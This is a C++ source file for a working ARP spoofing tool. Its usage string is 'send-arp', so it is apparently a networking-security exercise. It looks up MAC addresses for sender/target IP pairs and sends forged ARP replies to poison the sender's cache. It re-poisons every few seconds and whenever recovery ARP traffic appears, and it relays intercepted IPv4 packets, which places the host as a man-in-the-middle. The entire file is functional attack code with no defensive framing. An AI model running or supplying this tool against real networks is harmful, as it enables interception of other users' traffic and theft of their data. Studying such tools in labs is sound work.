#include <cstdio>
#include <cstring>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <net/if.h>
#include <netinet/in.h>
#include <pcap.h>
#include <stdbool.h>
#include "ethhdr.h"
#include "arphdr.h"

#pragma pack(push, 1)
struct EthArpPacket final {
	EthHdr eth_;
	ArpHdr arp_;
};

struct Ipv4 {
	uint8_t vhl;
	uint8_t tos;
	uint16_t len;
	uint16_t id;
	uint16_t offset;
	uint8_t ttl;
	uint8_t proto;
	uint16_t checksum;
	Ip src;
	Ip dst;
};
#pragma pack(pop)

struct spoof_flow {
	Ip s_ip;
	Ip t_ip;
	Mac s_mac;
	Mac t_mac;
};

int fetch_my_network_info(char* dev, Mac* my_mac, Ip* my_ip) {
	int fd = socket(AF_INET, SOCK_DGRAM, 0);
	if (fd < 0) return -1;

	struct ifreq ifr;
	memset(&ifr, 0, sizeof(ifr));
	strncpy(ifr.ifr_name, dev, IFNAMSIZ - 1);

	if (ioctl(fd, SIOCGIFADDR, &ifr) < 0) {
		close(fd);
		return -1;
	}
	struct sockaddr_in* sin = (struct sockaddr_in*)&ifr.ifr_addr;
	*my_ip = Ip(ntohl(sin -> sin_addr.s_addr));

	if (ioctl(fd, SIOCGIFHWADDR, &ifr) < 0) {
		close(fd);
		return -1;
	}
	*my_mac = Mac((uint8_t*)ifr.ifr_hwaddr.sa_data);
	close(fd);

	return 0;
}

int send_custom_arp(pcap_t* handle, uint16_t op, Mac eth_dmac, Mac eth_smac, Mac arp_smac, Mac arp_tmac, Ip arp_sip, Ip arp_tip) {
	EthArpPacket pkt;
	pkt.eth_.dmac_ = eth_dmac;
	pkt.eth_.smac_ = eth_smac;
	pkt.eth_.type_ = htons(EthHdr::Arp);
	pkt.arp_.hrd_ = htons(ArpHdr::ETHER);
	pkt.arp_.pro_ = htons(EthHdr::Ip4);
	pkt.arp_.hln_ = Mac::Size;
	pkt.arp_.pln_ = Ip::Size;
	pkt.arp_.op_ = htons(op);
	pkt.arp_.smac_ = arp_smac;
	pkt.arp_.sip_ = htonl(arp_sip);
	pkt.arp_.tmac_ = arp_tmac;
	pkt.arp_.tip_ = htonl(arp_tip);

	return pcap_sendpacket(handle, (const u_char*)&pkt, sizeof(EthArpPacket));
}

int find_mac_addr(pcap_t* handle, Ip my_ip, Mac my_mac, Ip req_ip, Mac* res_mac) {
	if (send_custom_arp(handle, ArpHdr::Request, Mac::broadcastMac(), my_mac, my_mac, Mac::nullMac(), my_ip, req_ip) != 0) {
		return -1;
	}

	while (true) {
		struct pcap_pkthdr* hdr;
		const u_char* pkt;
		int res = pcap_next_ex(handle, &hdr, &pkt);

		if (res > 0) {
			if (hdr -> caplen >= sizeof(EthArpPacket)) {
				EthHdr* eth = (EthHdr*)pkt;
				if (eth -> type() == EthHdr::Arp) {
					ArpHdr* arp = (ArpHdr*)(pkt + sizeof(EthHdr));
					if (arp -> op() == ArpHdr::Reply && arp -> sip() == req_ip) {
						*res_mac = arp -> smac();
						return 0;
					}
				}
			}
		} else if (res == PCAP_ERROR || res == PCAP_ERROR_BREAK) {
			break;
		}
	}
	return -1;
}

int main(int argc, char* argv[]) {
	if (argc < 4 || (argc % 2) != 0) {
		printf("syntax: send-arp <interface> <sender ip> <target ip> [...]\n");
		return -1;
	}

	Mac my_mac;
	Ip my_ip;
	if (fetch_my_network_info(argv[1], &my_mac, &my_ip) != 0) {
		return -1;
	}

	char errbuf[PCAP_ERRBUF_SIZE];
	pcap_t* pcap = pcap_open_live(argv[1], 9000, 1, 1, errbuf);
	if (pcap == NULL) {
		return -1;
	}

	int pair_cnt = (argc - 2) / 2;
	spoof_flow* targets = new spoof_flow[pair_cnt];

	for (int i = 0; i < pair_cnt; i++) {
		targets[i].s_ip = Ip(argv[i * 2 + 2]);
		targets[i].t_ip = Ip(argv[i * 2 + 3]);
		
		if (find_mac_addr(pcap, my_ip, my_mac, targets[i].s_ip, &targets[i].s_mac) != 0 || 
			find_mac_addr(pcap, my_ip, my_mac, targets[i].t_ip, &targets[i].t_mac) != 0) {
			delete[] targets;
			pcap_close(pcap);
			return -1;
		}

		for (int k = 0; k < 5; k++) {
			send_custom_arp(pcap, ArpHdr::Reply, targets[i].s_mac, my_mac, my_mac, targets[i].s_mac, targets[i].t_ip, targets[i].s_ip);
		}
	}

	long last_inject_sec = 0;

	while (true) {
		struct pcap_pkthdr* hdr;
		const u_char* pkt;
		int res = pcap_next_ex(pcap, &hdr, &pkt);

		if (res == 0) continue;
		if (res == PCAP_ERROR || res == PCAP_ERROR_BREAK) break;

		if (last_inject_sec == 0) {
			last_inject_sec = hdr -> ts.tv_sec;
		}

		if (hdr -> ts.tv_sec - last_inject_sec >= 3) {
			for (int i = 0; i < pair_cnt; i++) {
				for (int k = 0; k < 5; k++) {
					send_custom_arp(pcap, ArpHdr::Reply, targets[i].s_mac, my_mac, my_mac, targets[i].s_mac, targets[i].t_ip, targets[i].s_ip);
				}
			}
			last_inject_sec = hdr -> ts.tv_sec;
		}

		if (hdr -> caplen < sizeof(EthHdr)) continue;
		EthHdr* eth = (EthHdr*)pkt;

		if (eth -> type() == EthHdr::Arp) {
			if (hdr -> caplen < sizeof(EthArpPacket)) continue;
			ArpHdr* arp = (ArpHdr*)(pkt + sizeof(EthHdr));

			for (int i = 0; i < pair_cnt; i++) {
				bool need_reinfect = false;
				
				if (arp -> sip() == targets[i].s_ip && arp -> tip() == targets[i].t_ip) {
					need_reinfect = true;
				}
				if (arp -> sip() == targets[i].t_ip && arp -> tip() == targets[i].s_ip) {
					need_reinfect = true;
				}

				if (need_reinfect) {
					for (int k = 0; k < 5; k++) {
						send_custom_arp(pcap, ArpHdr::Reply, targets[i].s_mac, my_mac, my_mac, targets[i].s_mac, targets[i].t_ip, targets[i].s_ip);
					}
				}
			}
		} else if (eth -> type() == EthHdr::Ip4) {
			if (hdr -> caplen < sizeof(EthHdr) + sizeof(Ipv4)) continue;
			Ipv4* ip = (Ipv4*)(pkt + sizeof(EthHdr));

			Ip pkt_src = ntohl((uint32_t)ip -> src);
			Ip pkt_dst = ntohl((uint32_t)ip -> dst);

			if (eth -> dmac() == my_mac && pkt_dst != my_ip && pkt_src != my_ip) {
				for (int i = 0; i < pair_cnt; i++) {
					Mac fwd_mac = Mac::nullMac();

					if (pkt_src == targets[i].s_ip) {
						fwd_mac = targets[i].t_mac;
					} else if (pkt_dst == targets[i].s_ip) {
						fwd_mac = targets[i].s_mac;
					}

					if (!fwd_mac.isNull()) {
						u_char* fwd_pkt = new u_char[hdr -> caplen];
						memcpy(fwd_pkt, pkt, hdr -> caplen);
						
						((EthHdr*)fwd_pkt) -> smac_ = my_mac;
						((EthHdr*)fwd_pkt) -> dmac_ = fwd_mac;
						
						pcap_sendpacket(pcap, fwd_pkt, hdr -> caplen);
						delete[] fwd_pkt;
						break;
					}
				}
			}
		}
	}

	delete[] targets;
	pcap_close(pcap);
	return 0;
}
